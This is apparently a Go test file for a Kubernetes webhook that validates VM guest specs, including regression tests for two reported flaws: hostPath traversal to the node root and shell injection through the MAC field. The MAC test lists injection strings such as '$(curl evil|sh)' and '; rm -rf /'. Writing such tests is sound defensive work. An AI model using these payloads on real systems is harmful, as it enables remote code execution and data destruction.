package swiftguest

import (
	"strconv"
	"strings"
	"testing"

	corev1 "k8s.io/api/core/v1"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"

	swiftv1alpha1 "github.com/kubeswift-io/kubeswift/api/swift/v1alpha1"
)

// testAllowAllHostPaths is used by tests that predate host-path confinement and
// are not exercising it. Confinement is covered by internal/webhook/hostpath
// and by TestValidateFilesystems_HostPathConfinement below.
var testAllowAllHostPaths = []string{"/"}

func guest(mut func(*swiftv1alpha1.SwiftGuest)) *swiftv1alpha1.SwiftGuest {
	g := &swiftv1alpha1.SwiftGuest{
		ObjectMeta: metav1.ObjectMeta{Name: "g", Namespace: "ns"},
		Spec: swiftv1alpha1.SwiftGuestSpec{
			ImageRef:      &corev1.LocalObjectReference{Name: "img"},
			GuestClassRef: corev1.LocalObjectReference{Name: "cls"},
		},
	}
	if mut != nil {
		mut(g)
	}
	return g
}

func errContains(t *testing.T, err error, want string) {
	t.Helper()
	if err == nil || !strings.Contains(err.Error(), want) {
		t.Fatalf("err = %v, want containing %q", err, want)
	}
}

func TestValidate_BootSourceExclusivity(t *testing.T) {
	// imageRef alone: OK.
	if err := validateSwiftGuest(guest(nil), testAllowAllHostPaths); err != nil {
		t.Errorf("imageRef-only should be valid: %v", err)
	}
	// kernelRef alone: OK.
	if err := validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.ImageRef = nil
		g.Spec.KernelRef = &corev1.LocalObjectReference{Name: "k"}
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("kernelRef-only should be valid: %v", err)
	}
	// cloneFromSnapshot (with guestClassRef, which the CRD requires): OK.
	if err := validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.ImageRef = nil
		g.Spec.CloneFromSnapshot = &swiftv1alpha1.CloneFromSnapshotSource{
			SnapshotRef: corev1.LocalObjectReference{Name: "snap"},
		}
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("cloneFromSnapshot should be valid: %v", err)
	}
	// cloneFromSnapshot without guestClassRef: rejected (CRD requires it; webhook aligned).
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.ImageRef = nil
		g.Spec.GuestClassRef = corev1.LocalObjectReference{}
		g.Spec.CloneFromSnapshot = &swiftv1alpha1.CloneFromSnapshotSource{SnapshotRef: corev1.LocalObjectReference{Name: "snap"}}
	}), testAllowAllHostPaths), "spec.guestClassRef.name is required")
	// none set.
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) { g.Spec.ImageRef = nil }), testAllowAllHostPaths),
		"exactly one of spec.imageRef")
	// two set (imageRef + cloneFromSnapshot).
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.CloneFromSnapshot = &swiftv1alpha1.CloneFromSnapshotSource{SnapshotRef: corev1.LocalObjectReference{Name: "snap"}}
	}), testAllowAllHostPaths), "exactly one of spec.imageRef")
}

func TestValidate_OSType(t *testing.T) {
	// default (unset) osType + imageRef: OK (no behaviour change for existing guests).
	if err := validateSwiftGuest(guest(nil), testAllowAllHostPaths); err != nil {
		t.Errorf("unset osType should be valid: %v", err)
	}
	// explicit linux + imageRef: OK.
	if err := validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.OSType = swiftv1alpha1.OSTypeLinux
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("linux + imageRef should be valid: %v", err)
	}
	// windows + imageRef (disk boot): OK.
	if err := validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.OSType = swiftv1alpha1.OSTypeWindows
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("windows + imageRef should be valid: %v", err)
	}
	// windows + kernelRef: rejected (Windows is disk-boot only).
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.ImageRef = nil
		g.Spec.KernelRef = &corev1.LocalObjectReference{Name: "k"}
		g.Spec.OSType = swiftv1alpha1.OSTypeWindows
	}), testAllowAllHostPaths), "windows requires disk boot")
	// windows + gpuProfileRef: rejected (GPU-to-Windows out of scope v1).
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.OSType = swiftv1alpha1.OSTypeWindows
		g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "gpu"}
	}), testAllowAllHostPaths), "GPU passthrough")
	// invalid enum value: rejected (defense-in-depth beyond the CRD schema).
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.OSType = swiftv1alpha1.OSType("bsd")
	}), testAllowAllHostPaths), "spec.osType must be linux or windows")
}

func TestValidate_CloneFromSnapshotRules(t *testing.T) {
	cloneGuest := func(mut func(*swiftv1alpha1.SwiftGuest)) *swiftv1alpha1.SwiftGuest {
		return guest(func(g *swiftv1alpha1.SwiftGuest) {
			g.Spec.ImageRef = nil
			g.Spec.GuestClassRef = corev1.LocalObjectReference{}
			g.Spec.CloneFromSnapshot = &swiftv1alpha1.CloneFromSnapshotSource{
				SnapshotRef: corev1.LocalObjectReference{Name: "snap"},
			}
			if mut != nil {
				mut(g)
			}
		})
	}
	// missing snapshotRef.name.
	errContains(t, validateSwiftGuest(cloneGuest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.CloneFromSnapshot.SnapshotRef.Name = ""
	}), testAllowAllHostPaths), "snapshotRef.name is required")
	// gpuProfileRef + cloneFromSnapshot: rejected.
	errContains(t, validateSwiftGuest(cloneGuest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "gpu"}
	}), testAllowAllHostPaths), "mutually exclusive with GPU passthrough")
}

func TestValidate_GuestClassRequiredForImageBoot(t *testing.T) {
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.GuestClassRef = corev1.LocalObjectReference{}
	}), testAllowAllHostPaths), "spec.guestClassRef.name is required")
}

func hostPathFS(name string, mut func(*swiftv1alpha1.Filesystem)) swiftv1alpha1.Filesystem {
	hp := "/srv/" + name
	fs := swiftv1alpha1.Filesystem{
		Name:   name,
		Source: swiftv1alpha1.FilesystemSource{HostPath: &hp},
	}
	if mut != nil {
		mut(&fs)
	}
	return fs
}

func TestValidate_Filesystems(t *testing.T) {
	// Valid: two distinct shares, one hostPath one PVC.
	g := guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{
			hostPathFS("data", nil),
			{Name: "pvc", Source: swiftv1alpha1.FilesystemSource{
				PVCRef: &corev1.LocalObjectReference{Name: "claim"}}},
		}
	})
	if err := validateSwiftGuest(g, testAllowAllHostPaths); err != nil {
		t.Fatalf("valid filesystems rejected: %v", err)
	}

	// Duplicate name.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{hostPathFS("dup", nil), hostPathFS("dup", nil)}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "is duplicated")

	// Duplicate effective tag (one explicit, one defaulted from name).
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{
			hostPathFS("a", func(f *swiftv1alpha1.Filesystem) { f.Tag = "shared" }),
			hostPathFS("shared", nil),
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "tag")

	// Both sources set.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{
			hostPathFS("both", func(f *swiftv1alpha1.Filesystem) {
				f.Source.PVCRef = &corev1.LocalObjectReference{Name: "claim"}
			}),
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "not both")

	// No source set.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{{Name: "empty"}}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "exactly one of hostPath or pvcRef")

	// Rejected with gpuProfileRef (CH-only in v1).
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "gpu"}
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{hostPathFS("data", nil)}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "gpuProfileRef")

	// Rejected with Windows (no virtio-fs guest driver in v1).
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.OSType = swiftv1alpha1.OSTypeWindows
		g.Spec.Filesystems = []swiftv1alpha1.Filesystem{hostPathFS("data", nil)}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "windows")
}

func TestValidate_VhostUserInterfaces(t *testing.T) {
	// Valid: a bridge primary + a vhost-user NIC with a socket.
	g := guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Interfaces = []swiftv1alpha1.GuestInterface{
			{Name: "mgmt"},
			{Name: "fast0", Type: swiftv1alpha1.InterfaceTypeVhostUser, Socket: "/var/run/vhost/fast0.sock"},
		}
	})
	if err := validateSwiftGuest(g, testAllowAllHostPaths); err != nil {
		t.Fatalf("valid vhost-user rejected: %v", err)
	}

	// Missing socket.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Interfaces = []swiftv1alpha1.GuestInterface{
			{Name: "fast0", Type: swiftv1alpha1.InterfaceTypeVhostUser},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "requires a socket")

	// networkRef not allowed.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Interfaces = []swiftv1alpha1.GuestInterface{
			{Name: "fast0", Type: swiftv1alpha1.InterfaceTypeVhostUser,
				Socket: "/s.sock", NetworkRef: &swiftv1alpha1.NetworkReference{Name: "nad"}},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "networkRef")

	// resourceName not allowed.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.Interfaces = []swiftv1alpha1.GuestInterface{
			{Name: "fast0", Type: swiftv1alpha1.InterfaceTypeVhostUser,
				Socket: "/s.sock", ResourceName: "intel.com/sriov"},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "resourceName")

	// Rejected with gpuProfileRef (CH-only in v1).
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "gpu"}
		g.Spec.Interfaces = []swiftv1alpha1.GuestInterface{
			{Name: "fast0", Type: swiftv1alpha1.InterfaceTypeVhostUser, Socket: "/s.sock"},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "gpuProfileRef")
}

func TestValidate_VhostUserDevices(t *testing.T) {
	// Valid: a blk + a generic with virtioId.
	g := guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.VhostUserDevices = []swiftv1alpha1.VhostUserDevice{
			{Name: "disk0", Type: swiftv1alpha1.VhostUserDeviceTypeBlk, Socket: "/run/spdk/0"},
			{Name: "gen0", Type: swiftv1alpha1.VhostUserDeviceTypeGeneric, Socket: "/run/x/g", VirtioID: "block"},
		}
	})
	if err := validateSwiftGuest(g, testAllowAllHostPaths); err != nil {
		t.Fatalf("valid vhost-user devices rejected: %v", err)
	}

	// Missing socket.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.VhostUserDevices = []swiftv1alpha1.VhostUserDevice{
			{Name: "d", Type: swiftv1alpha1.VhostUserDeviceTypeBlk},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "socket is required")

	// Generic without virtioId.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.VhostUserDevices = []swiftv1alpha1.VhostUserDevice{
			{Name: "d", Type: swiftv1alpha1.VhostUserDeviceTypeGeneric, Socket: "/s"},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "virtioId")

	// Bad type.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.VhostUserDevices = []swiftv1alpha1.VhostUserDevice{
			{Name: "d", Type: "weird", Socket: "/s"},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "must be blk or generic")

	// Duplicate name.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.VhostUserDevices = []swiftv1alpha1.VhostUserDevice{
			{Name: "d", Type: swiftv1alpha1.VhostUserDeviceTypeBlk, Socket: "/a"},
			{Name: "d", Type: swiftv1alpha1.VhostUserDeviceTypeBlk, Socket: "/b"},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "duplicated")

	// Rejected with gpuProfileRef.
	g = guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "gpu"}
		g.Spec.VhostUserDevices = []swiftv1alpha1.VhostUserDevice{
			{Name: "d", Type: swiftv1alpha1.VhostUserDeviceTypeBlk, Socket: "/s"},
		}
	})
	errContains(t, validateSwiftGuest(g, testAllowAllHostPaths), "gpuProfileRef")
}

func TestValidate_DataDisks(t *testing.T) {
	gi := func(refs ...swiftv1alpha1.DataDiskRef) *swiftv1alpha1.SwiftGuest {
		return guest(func(g *swiftv1alpha1.SwiftGuest) { g.Spec.DataDiskRefs = refs })
	}

	// Valid: a blank Block disk (default mode).
	if err := validateSwiftGuest(gi(swiftv1alpha1.DataDiskRef{
		Name:  "db",
		Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("100Gi")},
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("blank Block disk should be valid: %v", err)
	}

	// Valid: blank with explicit Filesystem mode.
	if err := validateSwiftGuest(gi(swiftv1alpha1.DataDiskRef{
		Name:  "fs",
		Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("10Gi"), VolumeMode: corev1.PersistentVolumeFilesystem},
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("blank Filesystem disk should be valid: %v", err)
	}

	// Valid: image-backed and an attached-as-disk PVC and a plain fs PVC.
	if err := validateSwiftGuest(gi(
		swiftv1alpha1.DataDiskRef{Name: "img", ImageRef: &corev1.LocalObjectReference{Name: "i"}},
		swiftv1alpha1.DataDiskRef{Name: "vmpvc", PVCRef: &corev1.LocalObjectReference{Name: "p"}, AttachAsDisk: true},
		swiftv1alpha1.DataDiskRef{Name: "fspvc", PVCRef: &corev1.LocalObjectReference{Name: "q"}},
	), testAllowAllHostPaths); err != nil {
		t.Errorf("mixed image/pvc disks should be valid: %v", err)
	}

	// Invalid: no source kind.
	errContains(t, validateSwiftGuest(gi(swiftv1alpha1.DataDiskRef{Name: "empty"}), testAllowAllHostPaths),
		"exactly one of imageRef, pvcRef, or blank")

	// Invalid: two source kinds.
	errContains(t, validateSwiftGuest(gi(swiftv1alpha1.DataDiskRef{
		Name:     "two",
		ImageRef: &corev1.LocalObjectReference{Name: "i"},
		Blank:    &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("1Gi")},
	}), testAllowAllHostPaths), "exactly one of imageRef, pvcRef, or blank")

	// Invalid: blank size 0.
	errContains(t, validateSwiftGuest(gi(swiftv1alpha1.DataDiskRef{
		Name:  "zero",
		Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("0")},
	}), testAllowAllHostPaths), "blank.size must be greater than 0")

	// Invalid: attachAsDisk without pvcRef.
	errContains(t, validateSwiftGuest(gi(swiftv1alpha1.DataDiskRef{
		Name:         "bad",
		Blank:        &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("1Gi")},
		AttachAsDisk: true,
	}), testAllowAllHostPaths), "attachAsDisk is only valid with pvcRef")

	// Invalid: duplicate names.
	errContains(t, validateSwiftGuest(gi(
		swiftv1alpha1.DataDiskRef{Name: "dup", Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("1Gi")}},
		swiftv1alpha1.DataDiskRef{Name: "dup", Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("2Gi")}},
	), testAllowAllHostPaths), "duplicated")

	// Invalid: a plural entry named "data" collides with the singular shorthand.
	errContains(t, validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.DataDiskRef = &corev1.LocalObjectReference{Name: "data-img"}
		g.Spec.DataDiskRefs = []swiftv1alpha1.DataDiskRef{
			{Name: "data", Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("1Gi")}},
		}
	}), testAllowAllHostPaths), "collides with the implicit name of spec.dataDiskRef")

	// Invalid: more than 8 data disks.
	many := make([]swiftv1alpha1.DataDiskRef, 9)
	for i := range many {
		many[i] = swiftv1alpha1.DataDiskRef{Name: "d" + strconv.Itoa(i), Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("1Gi")}}
	}
	errContains(t, validateSwiftGuest(gi(many...), testAllowAllHostPaths), "at most 8 data disks")

	// Valid: data disks compose with GPU (no usesGPU rejection).
	if err := validateSwiftGuest(guest(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "gpu"}
		g.Spec.DataDiskRefs = []swiftv1alpha1.DataDiskRef{
			{Name: "db", Blank: &swiftv1alpha1.BlankDiskSpec{Size: resource.MustParse("50Gi")}},
		}
	}), testAllowAllHostPaths); err != nil {
		t.Errorf("data disk + GPU should be valid: %v", err)
	}
}

// TestValidateFilesystems_HostPathConfinement pins the reported Critical: a
// namespaced tenant could set spec.filesystems[].source.hostPath to "/" and get
// the node root mounted read-write into their own VM, because the launcher is
// privileged and virtiofsd is handed the directory verbatim.
func TestValidateFilesystems_HostPathConfinement(t *testing.T) {
	withFS := func(hp string) *swiftv1alpha1.SwiftGuest {
		return guest(func(g *swiftv1alpha1.SwiftGuest) {
			g.Spec.Filesystems = []swiftv1alpha1.Filesystem{{
				Name:   "share",
				Source: swiftv1alpha1.FilesystemSource{HostPath: &hp},
			}}
		})
	}
	allowed := []string{"/srv/vm"}

	// The exploit, and the traversal that defeats a naive prefix check.
	for _, bad := range []string{"/", "/etc/kubernetes/pki", "/srv/vm/../../etc", "/srv/vmsecrets"} {
		if err := validateSwiftGuest(withFS(bad), allowed); err == nil {
			t.Errorf("accepted hostPath %q", bad)
		}
	}
	// The legitimate case still works.
	if err := validateSwiftGuest(withFS("/srv/vm/share1"), allowed); err != nil {
		t.Errorf("rejected an allowed hostPath: %v", err)
	}
	// Default posture: no allowlist configured -> nothing is mountable.
	if err := validateSwiftGuest(withFS("/srv/vm/share1"), nil); err == nil {
		t.Error("empty allowlist should deny every hostPath")
	}
}

// TestValidateInterfaces_MACInjection pins the shell-source injection: the MAC
// is written to an env file (network-init.sh: echo "SEC_MAC=$guest_mac") that
// launcher-entrypoint.sh sources with `. "$sec_env"`, so a value containing a
// command substitution executes in the privileged launcher.
func TestValidateInterfaces_MACInjection(t *testing.T) {
	withMAC := func(mac string) *swiftv1alpha1.SwiftGuest {
		return guest(func(g *swiftv1alpha1.SwiftGuest) {
			g.Spec.Interfaces = []swiftv1alpha1.GuestInterface{{
				Name: "net1", Type: swiftv1alpha1.InterfaceTypeBridge, MAC: mac,
			}}
		})
	}
	for _, bad := range []string{
		`52:54:00:aa:bb:cc$(curl evil|sh)`,
		"52:54:00:aa:bb:cc`whoami`",
		"52:54:00:aa:bb:cc; rm -rf /",
		"$(id)",
		"not-a-mac",
		"52:54:00:aa:bb",       // too short
		"52:54:00:aa:bb:cc:dd", // too long
	} {
		if err := validateSwiftGuest(withMAC(bad), testAllowAllHostPaths); err == nil {
			t.Errorf("accepted MAC %q", bad)
		}
	}
	for _, ok := range []string{"52:54:00:aa:bb:cc", "AA:BB:CC:DD:EE:FF", ""} {
		if err := validateSwiftGuest(withMAC(ok), testAllowAllHostPaths); err != nil {
			t.Errorf("rejected valid MAC %q: %v", ok, err)
		}
	}
}

func TestValidate_RootPVCRef(t *testing.T) {
	rootPVC := func(mut func(*swiftv1alpha1.SwiftGuest)) *swiftv1alpha1.SwiftGuest {
		return guest(func(g *swiftv1alpha1.SwiftGuest) {
			g.Spec.ImageRef = nil
			g.Spec.RootPVCRef = &corev1.LocalObjectReference{Name: "appliance"}
			if mut != nil {
				mut(g)
			}
		})
	}
	ok := map[string]func(*swiftv1alpha1.SwiftGuest){
		"alone":   nil,
		"windows": func(g *swiftv1alpha1.SwiftGuest) { g.Spec.OSType = swiftv1alpha1.OSTypeWindows },
		"gpu":     func(g *swiftv1alpha1.SwiftGuest) { g.Spec.GPUProfileRef = &corev1.LocalObjectReference{Name: "p"} },
	}
	for name, mut := range ok {
		if err := validateSwiftGuest(rootPVC(mut), testAllowAllHostPaths); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
	errContains(t, validateSwiftGuest(rootPVC(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.ImageRef = &corev1.LocalObjectReference{Name: "img"}
	}), testAllowAllHostPaths), "exactly one of")
	errContains(t, validateSwiftGuest(rootPVC(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.RootPVCRef.Name = ""
	}), testAllowAllHostPaths), "spec.rootPVCRef.name is required")
	errContains(t, validateSwiftGuest(rootPVC(func(g *swiftv1alpha1.SwiftGuest) {
		g.Spec.DataDiskRefs = []swiftv1alpha1.DataDiskRef{{Name: "d", AttachAsDisk: true, PVCRef: &corev1.LocalObjectReference{Name: "appliance"}}}
	}), testAllowAllHostPaths), `also the guest's data disk "d"`)

	v := &Validator{}
	other := rootPVC(func(g *swiftv1alpha1.SwiftGuest) { g.Spec.RootPVCRef.Name = "other" })
	_, err := v.ValidateUpdate(t.Context(), rootPVC(nil), other)
	errContains(t, err, "immutable")
	_, err = v.ValidateUpdate(t.Context(), guest(nil), other)
	errContains(t, err, "immutable")
}
